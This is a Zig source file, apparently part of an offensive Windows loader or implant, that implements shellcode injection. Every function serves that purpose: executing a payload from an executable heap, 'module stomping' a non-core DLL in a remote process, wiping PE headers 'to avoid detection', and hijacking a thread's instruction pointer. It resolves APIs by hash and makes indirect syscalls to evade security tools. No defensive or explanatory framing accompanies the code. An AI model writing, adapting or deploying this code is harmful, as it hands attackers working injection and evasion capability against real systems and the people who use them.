const std = @import("std");
const common = @import("../common.zig");
const resolver = @import("../resolver.zig");
const defs = @import("../definitions/definitions.zig");
const syscalls = @import("syscalls.zig");
const processes = @import("processes.zig");
const dbg = common.dbg;

/// Unified Injector module containing various injection techniques
/// Techniques:
/// 1. Local Heap Injection (executeViaHeap)
/// 2. Module Stomping (moduleStomping) - Advanced remote injection
/// 3. Smart Injection (smartInject) - Auto find or spawn process

// ===================================================================
// High-Level Injection Wrappers
// ===================================================================

pub fn smartInject(payload: []const u8, process_name: []const u8) !void {
    const allocator = std.heap.page_allocator;

    // 1. Try to find existing process
    var target_pid = try processes.findProcessIdByName(allocator, process_name);
    var spawned_new = false;
    var process_handle: ?common.HANDLE = null;
    var thread_handle: ?common.HANDLE = null;

    if (target_pid == null) {
        dbg("[Smart] Process '{s}' not found, spawning new...", .{process_name});
        const spawn_res = try spawnSuspendedProcess(process_name);
        target_pid = spawn_res.pid;
        process_handle = spawn_res.hProcess;
        thread_handle = spawn_res.hThread;
        spawned_new = true;
    } else {
        dbg("[Smart] Found '{s}' (PID: {d}).", .{ process_name, target_pid.? });
    }

    // 2. Perform Injection
    try moduleStomping(target_pid.?, payload, process_handle);

    // 3. Resume if spawned new
    if (spawned_new) {
        dbg("[Smart] Resuming spawned process...", .{});
        _ = syscalls.callSyscall(defs.HASHES.H_NTDLL, defs.HASHES.H_NTRESUMETHREAD, .{ thread_handle.?, @as(?*u32, null) });
        _ = syscalls.callSyscall(defs.HASHES.H_NTDLL, defs.HASHES.H_NTCLOSE, .{process_handle.?});
        _ = syscalls.callSyscall(defs.HASHES.H_NTDLL, defs.HASHES.H_NTCLOSE, .{thread_handle.?});
    }
}

fn spawnSuspendedProcess(name: []const u8) !struct { pid: u32, hProcess: common.HANDLE, hThread: common.HANDLE } {
    const pCPW: defs.KERNEL32.CREATE_PROCESS = @ptrCast(resolver.resolveAPI(defs.HASHES.H_KERNEL32, defs.HASHES.H_CREATEPROCESSW) orelse return error.APIResolveFailed);

    var si = std.mem.zeroInit(defs.PROCESS.STARTUPINFOW, .{ .cb = @sizeOf(defs.PROCESS.STARTUPINFOW) });
    var pi: defs.PROCESS.PROCESS_INFORMATION = undefined;

    // Convert name to UTF-16 with sentinel
    var name_u16: [256:0]u16 = undefined;
    const len = std.unicode.utf8ToUtf16Le(&name_u16, name) catch return error.InvalidName;
    name_u16[len] = 0;

    if (pCPW(null, &name_u16, null, null, false, 0x00000004, null, null, &si, &pi) == 0) {
        return error.SpawnFailed;
    }

    dbg("[Smart] Spawned PID: {d}, hProcess: 0x{X}, hThread: 0x{X}", .{ pi.dwProcessId, @intFromPtr(pi.hProcess), @intFromPtr(pi.hThread) });

    return .{ .pid = pi.dwProcessId, .hProcess = pi.hProcess.?, .hThread = pi.hThread.? };
}

// ===================================================================
// Local Injection Methods
// ===================================================================

pub inline fn allocateMemoryNt(size: usize) ?*anyopaque {
    var addr: ?*anyopaque = null;
    var region_size: usize = size;

    // Use Universal callSyscall
    const status = syscalls.callSyscall(defs.HASHES.H_NTDLL, defs.HASHES.H_NTALLOCATEVIRTUALMEMORY, .{
        @as(usize, 0xFFFFFFFFFFFFFFFF), // Current process handle
        &addr,
        @as(usize, 0),
        &region_size,
        defs.MEM_COMMIT | defs.MEM_RESERVE,
        defs.PAGE_READWRITE,
    });

    if (status != 0) {
        dbg("NtAllocateVirtualMemory failed with status 0x{X}", .{status});
        return null;
    }
    return addr;
}

pub inline fn executeViaHeap(payload: []const u8) void {
    dbg("Attempting Heap-based execution (payload len: {d})", .{payload.len});

    // Resolve APIs for Heap management
    const pHC: defs.KERNEL32.H_CREATE = @ptrCast(resolver.resolveAPI(defs.HASHES.H_KERNEL32, defs.HASHES.H_HEAPCREATE) orelse return);
    const pHA: defs.KERNEL32.H_ALLOC = @ptrCast(resolver.resolveAPI(defs.HASHES.H_KERNEL32, defs.HASHES.H_HEAPALLOC) orelse return);
    const pHD: defs.KERNEL32.H_DESTROY = @ptrCast(resolver.resolveAPI(defs.HASHES.H_KERNEL32, defs.HASHES.H_HEAPDESTROY) orelse return);

    const hHeap = pHC(defs.HEAP_CREATE_ENABLE_EXECUTE, 0, 0) orelse {
        dbg("HeapCreate failed", .{});
        return;
    };

    const pMem = pHA(hHeap, 0, payload.len) orelse {
        dbg("HeapAlloc failed", .{});
        _ = pHD(hHeap);
        return;
    };

    const dest = @as([*]u8, @ptrCast(pMem))[0..payload.len];
    @memcpy(dest, payload);

    // Use NtCreateThreadEx via Indirect Syscall
    var hThread: ?common.HANDLE = null;
    const status = syscalls.callSyscall(defs.HASHES.H_NTDLL, defs.HASHES.H_NTCREATETHREADEX, .{
        &hThread,
        @as(u32, 0x1FFFFF), // THREAD_ALL_ACCESS
        @as(?*anyopaque, null),
        @as(common.HANDLE, @ptrFromInt(0xFFFFFFFFFFFFFFFF)),
        pMem,
        @as(?*anyopaque, null),
        @as(u32, 0),
        @as(usize, 0),
        @as(usize, 0),
        @as(usize, 0),
        @as(?*anyopaque, null),
    });

    if (status == 0 and hThread != null) {
        dbg("Thread created via NtCreateThreadEx (Indirect), waiting...", .{});
        const pWF: defs.KERNEL32.W_OBJECT = @ptrCast(resolver.resolveAPI(defs.HASHES.H_KERNEL32, defs.HASHES.H_WAITFORSINGLEOBJECT) orelse return);
        const pCH: defs.KERNEL32.C_HANDLE = @ptrCast(resolver.resolveAPI(defs.HASHES.H_KERNEL32, defs.HASHES.H_CLOSEHANDLE) orelse return);
        _ = pWF(hThread.?, 0xFFFFFFFF);
        _ = pCH(hThread.?);
    } else {
        dbg("NtCreateThreadEx failed with status 0x{X}", .{status});
    }

    dbg("Destroying private heap...", .{});
    _ = pHD(hHeap);
}

// ===================================================================
// Remote Injection Methods: Module Stomping
// ===================================================================

pub fn moduleStomping(target_pid: u32, payload: []const u8, existing_hProcess: ?common.HANDLE) !void {
    dbg("[Stomp] Initiating injection into PID: {d}", .{target_pid});

    // 1. Open Target Process if not provided
    var hProcess: ?common.HANDLE = existing_hProcess;
    var owned_handle = false;

    if (hProcess == null) {
        var obj_attr = defs.NTDLL.OBJECT_ATTRIBUTES{
            .Length = @sizeOf(defs.NTDLL.OBJECT_ATTRIBUTES),
            .RootDirectory = null,
            .ObjectName = null,
            .Attributes = 0,
            .SecurityDescriptor = null,
            .SecurityQualityOfService = null,
        };
        var client_id = defs.THREAD.CLIENT_ID{
            .UniqueProcess = @ptrFromInt(target_pid),
            .UniqueThread = null,
        };

        const open_status = syscalls.callSyscall(defs.HASHES.H_NTDLL, defs.HASHES.H_NTOPENPROCESS, .{
            &hProcess,
            @as(u32, 0x1FFFFF),
            &obj_attr,
            &client_id,
        });

        if (open_status != 0 or hProcess == null) {
            dbg("[Stomp] NtOpenProcess failed: 0x{X}", .{open_status});
            return error.OpenProcessFailed;
        }
        owned_handle = true;
    }
    defer if (owned_handle) {
        _ = syscalls.callSyscall(defs.HASHES.H_NTDLL, defs.HASHES.H_NTCLOSE, .{hProcess});
    };

    // 2. Find a sacrificial module via Memory Scanning
    dbg("[Stomp] Scanning memory for sacrificial DLL...", .{});
    const target_addr = try findSacrificialMemory(hProcess.?, payload.len);
    dbg("[Stomp] Found sacrificial memory at: 0x{X}", .{@intFromPtr(target_addr)});

    // 3. Overwrite with Indirect Syscalls
    var base_addr = target_addr;
    var region_size: usize = payload.len;
    var old_prot: u32 = 0;

    // Change to RW
    var status = syscalls.callSyscall(defs.HASHES.H_NTDLL, defs.HASHES.H_NTPROTECTVIRTUALMEMORY, .{
        hProcess,
        &base_addr,
        &region_size,
        @as(u32, 0x04), // PAGE_READWRITE
        &old_prot,
    });
    if (status != 0) return error.ProtectRWFailed;

    // Write Shellcode
    status = syscalls.callSyscall(defs.HASHES.H_NTDLL, defs.HASHES.H_NTWRITEVIRTUALMEMORY, .{
        hProcess,
        target_addr,
        payload.ptr,
        payload.len,
        @as(?*usize, null),
    });
    if (status != 0) return error.WriteFailed;

    // Change to RX
    status = syscalls.callSyscall(defs.HASHES.H_NTDLL, defs.HASHES.H_NTPROTECTVIRTUALMEMORY, .{
        hProcess,
        &base_addr,
        &region_size,
        @as(u32, 0x20), // PAGE_EXECUTE_READ
        &old_prot,
    });
    if (status != 0) return error.ProtectRXFailed;

    dbg("[Stomp] Payload written to memory.", .{});

    // 4. Scrub PE Headers to avoid detection
    scrubHeaders(hProcess.?, target_addr);

    // 5. Trigger Execution via Hijack
    try hijackProcessThread(target_pid, target_addr);

    dbg("[Stomp] Mission complete.", .{});
}

pub fn scrubHeaders(hProcess: common.HANDLE, base_addr: ?*anyopaque) void {
    if (base_addr == null) return;
    var region_size: usize = 1024; // Scrub first 1KB
    var old_prot: u32 = 0;
    var base = base_addr;

    dbg("[Scrub] Clearing PE headers at 0x{X}", .{@intFromPtr(base_addr)});

    // Change protection to RW
    const status = syscalls.callSyscall(defs.HASHES.H_NTDLL, defs.HASHES.H_NTPROTECTVIRTUALMEMORY, .{
        hProcess,
        &base,
        &region_size,
        @as(u32, 0x04), // PAGE_READWRITE
        &old_prot,
    });
    if (status != 0) return;

    // Zero out the first 1024 bytes
    const zeros = [_]u8{0} ** 1024;
    _ = syscalls.callSyscall(defs.HASHES.H_NTDLL, defs.HASHES.H_NTWRITEVIRTUALMEMORY, .{
        hProcess,
        base_addr,
        &zeros,
        @as(usize, 1024),
        @as(?*usize, null),
    });

    // Restore protection (usually to whatever it was, but we might have changed it to RX later anyway)
    _ = syscalls.callSyscall(defs.HASHES.H_NTDLL, defs.HASHES.H_NTPROTECTVIRTUALMEMORY, .{
        hProcess,
        &base,
        &region_size,
        old_prot,
        &old_prot,
    });
}

fn findSacrificialMemory(hProcess: common.HANDLE, min_size: usize) !?*anyopaque {
    // Core DLL addresses to avoid (ASLR is system-wide for these)
    const hK32 = resolver.resolveAPI(defs.HASHES.H_KERNEL32, defs.HASHES.H_GETMODULEHANDLEW);
    const pGMH: defs.KERNEL32.GET_MODULE_HANDLE = if (hK32 != null) @ptrCast(hK32.?) else return error.GMHNotFound;

    const ntdll_base = @intFromPtr(pGMH(std.unicode.utf8ToUtf16LeStringLiteral("ntdll.dll")));
    const k32_base = @intFromPtr(pGMH(std.unicode.utf8ToUtf16LeStringLiteral("kernel32.dll")));
    const kb_base = @intFromPtr(pGMH(std.unicode.utf8ToUtf16LeStringLiteral("kernelbase.dll")));

    // Start scanning memory
    var addr: usize = 0x7FF000000000;
    while (addr < 0x7FFFFFFFFFFF) {
        var mbi: defs.NTDLL.MEMORY_BASIC_INFORMATION = undefined;
        var ret_len: usize = 0;

        const status = syscalls.callSyscall(defs.HASHES.H_NTDLL, defs.HASHES.H_NTQUERYVIRTUALMEMORY, .{
            hProcess,
            @as(?*anyopaque, @ptrFromInt(addr)),
            @as(u32, 0), // MemoryBasicInformation
            &mbi,
            @sizeOf(defs.NTDLL.MEMORY_BASIC_INFORMATION),
            &ret_len,
        });

        if (status != 0) {
            if (status == 0xC000000D) break;
            addr += 0x1000;
            continue;
        }

        const alloc_base = @intFromPtr(mbi.AllocationBase);

        // MEM_COMMIT (0x1000) AND MEM_IMAGE (0x1000000) AND large enough
        if (mbi.State == 0x1000 and mbi.Type == 0x1000000 and mbi.RegionSize >= min_size + 0x2000) {
            // Check if it's executable (likely .text) and NOT a core DLL
            if ((mbi.Protect == 0x20 or mbi.Protect == 0x40) and
                alloc_base != ntdll_base and alloc_base != k32_base and alloc_base != kb_base)
            {
                // Return a safe offset inside the module
                return @ptrFromInt(@intFromPtr(mbi.BaseAddress) + 0x1000);
            }
        }

        if (mbi.RegionSize == 0) addr += 0x1000 else addr += mbi.RegionSize;
    }

    return error.NoSuitableMemoryFound;
}

fn hijackProcessThread(pid: u32, target_rip: ?*anyopaque) !void {
    const buffer_size: usize = 2 * 1024 * 1024;
    const allocator = std.heap.page_allocator;
    const buffer = try allocator.alloc(u8, buffer_size);
    defer allocator.free(buffer);

    var ret_len: u32 = 0;
    const status = syscalls.callSyscall(defs.HASHES.H_NTDLL, defs.HASHES.H_NTQUERYSYSTEMINFORMATION, .{
        @as(u32, 5), // SystemProcessInformation
        buffer.ptr,
        @as(u32, @intCast(buffer_size)),
        &ret_len,
    });

    if (status != 0) return error.QueryInfoFailed;

    var offset: usize = 0;
    while (offset < buffer_size) {
        const p_info = @as(*align(1) const defs.PROCESS.SYSTEM_PROCESS_INFORMATION, @ptrCast(&buffer[offset]));
        if (@intFromPtr(p_info.UniqueProcessId) == pid) {
            if (p_info.NumberOfThreads > 0) {
                const t_info_ptr = @intFromPtr(p_info) + @sizeOf(defs.PROCESS.SYSTEM_PROCESS_INFORMATION);
                for (0..p_info.NumberOfThreads) |i| {
                    const t_info = @as(*align(1) const defs.THREAD.SYSTEM_THREAD_INFORMATION, @ptrFromInt(t_info_ptr + (i * @sizeOf(defs.THREAD.SYSTEM_THREAD_INFORMATION))));
                    const tid = @intFromPtr(t_info.ClientId.UniqueThread);
                    performHijack(tid, target_rip) catch continue;
                    return;
                }
            }
        }
        if (p_info.NextEntryOffset == 0) break;
        offset += p_info.NextEntryOffset;
    }
    return error.ThreadNotFound;
}

fn performHijack(tid: usize, rip: ?*anyopaque) !void {
    var hThread: ?common.HANDLE = null;
    var obj_attr = defs.NTDLL.OBJECT_ATTRIBUTES{
        .Length = @sizeOf(defs.NTDLL.OBJECT_ATTRIBUTES),
        .RootDirectory = null,
        .ObjectName = null,
        .Attributes = 0,
        .SecurityDescriptor = null,
        .SecurityQualityOfService = null,
    };
    var client_id = defs.THREAD.CLIENT_ID{
        .UniqueProcess = null,
        .UniqueThread = @ptrFromInt(tid),
    };

    var status = syscalls.callSyscall(defs.HASHES.H_NTDLL, defs.HASHES.H_NTOPENTHREAD, .{
        &hThread,
        @as(u32, 0x1FFFFF),
        &obj_attr,
        &client_id,
    });
    if (status != 0 or hThread == null) return error.OpenThreadFailed;
    defer _ = syscalls.callSyscall(defs.HASHES.H_NTDLL, defs.HASHES.H_NTCLOSE, .{hThread});

    _ = syscalls.callSyscall(defs.HASHES.H_NTDLL, defs.HASHES.H_NTSUSPENDTHREAD, .{ hThread, @as(?*u32, null) });
    var ctx align(16) = std.mem.zeroes(defs.THREAD.CONTEXT);
    ctx.ContextFlags = defs.THREAD.CONTEXT_CONTROL;
    status = syscalls.callSyscall(defs.HASHES.H_NTDLL, defs.HASHES.H_NTGETCONTEXTTHREAD, .{ hThread, &ctx });
    if (status == 0) {
        dbg("[Stomp] Hijacking TID {d}: RIP 0x{X} -> 0x{X}", .{ tid, ctx.Rip, @intFromPtr(rip) });
        ctx.Rip = @intFromPtr(rip);
        _ = syscalls.callSyscall(defs.HASHES.H_NTDLL, defs.HASHES.H_NTSETCONTEXTTHREAD, .{ hThread, &ctx });
    }
    _ = syscalls.callSyscall(defs.HASHES.H_NTDLL, defs.HASHES.H_NTRESUMETHREAD, .{ hThread, @as(?*u32, null) });
}
